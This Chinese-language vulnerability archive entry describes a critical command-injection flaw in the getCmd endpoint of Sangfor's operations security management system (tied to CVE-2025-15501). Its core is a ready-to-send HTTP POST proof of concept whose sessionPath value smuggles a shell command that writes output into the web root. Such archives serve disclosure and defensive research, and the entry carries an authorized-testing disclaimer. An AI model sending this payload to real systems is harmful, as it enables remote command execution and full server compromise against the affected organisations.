---
title: 深信服运维安全管理系统 /isomp-protocol/protocol/getCmd 命令执行漏洞
cve: ''
severity: 严重
type: 命令执行
vendor: 深信服
product: 深信服运维安全管理系统
published: '2026-01-23'
poc: Public
language: http
source: https://gobysec.net/updates#Sangfor
biupoc_url: https://poc.biu.life/ti/Z3iXt8I6QLqe8t2nQ4gyc33jaSRxCSxD3dh6Oe0G3rR8ufKWbIUtyO6KgfjRYOGcJxTrIf2amsuzlk5xauiGVNYHzi1MEs66VwrGs9QwuSA_2lLSofErfKEjtYZFqFN87IZVpStDjW40yQ
references:
- https://github.com/master-abc/cve/issues/12
- https://nvd.nist.gov/vuln/detail/CVE-2025-15501
- https://vuldb.com/vuln/340346
- https://cve.imfht.com/detail/CVE-2025-15501
- https://cve.imfht.com/intel/535701
- https://avd.aliyun.com/detail?id=AVD-2025-15501
- https://cve.scap.org.cn/vulnerability/VHN-343862
- https://radar.offseq.com/threat/cve-2025-15500-os-command-injection-in-sangfor-ope-5c54cb5a
---

# 深信服运维安全管理系统 /isomp-protocol/protocol/getCmd 命令执行漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Z3iXt8I6QLqe8t2nQ4gyc33jaSRxCSxD3dh6Oe0G3rR8ufKWbIUtyO6KgfjRYOGcJxTrIf2amsuzlk5xauiGVNYHzi1MEs66VwrGs9QwuSA_2lLSofErfKEjtYZFqFN87IZVpStDjW40yQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：命令执行
- **影响产品**：深信服运维安全管理系统
- **收录日期**：2026-01-23
- **PoC 状态**：Public

## 描述

深信服运维安全管理系统是一款用于统一运维审计和权限管理的安全管理系统。该系统的/isomp-protocol/protocol/getCmd接口存在命令注入漏洞，攻击者通过构造恶意的sessionPath参数，可以注入并远程执行任意系统命令，从而完全控制服务器。

## PoC

```http
POST /isomp-protocol/protocol/getCmd HTTP/1.1
Host: 
Content-Type: application/x-www-form-urlencoded; charset=UTF-8
Content-Length: 72
Accept-Encoding: gzip
Connection: keep-alive
User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/16.3 Mobile/15E148 Safari/604.1

sessionPath=;id>/usr/local/tomcat/webapps/isomp-protocol/qwer.txt;&sid=1
```

独立文件：[`pocs/2026/2026_深信服运维安全管理系统-isomp-protocol-protocol-getcmd-命令执行漏洞.http`](../../pocs/2026/2026_深信服运维安全管理系统-isomp-protocol-protocol-getcmd-命令执行漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#Sangfor
- https://github.com/master-abc/cve/issues/12
- https://nvd.nist.gov/vuln/detail/CVE-2025-15501
- https://vuldb.com/vuln/340346
- https://cve.imfht.com/detail/CVE-2025-15501
- https://cve.imfht.com/intel/535701
- https://avd.aliyun.com/detail?id=AVD-2025-15501
- https://cve.scap.org.cn/vulnerability/VHN-343862
- https://radar.offseq.com/threat/cve-2025-15500-os-command-injection-in-sangfor-ope-5c54cb5a
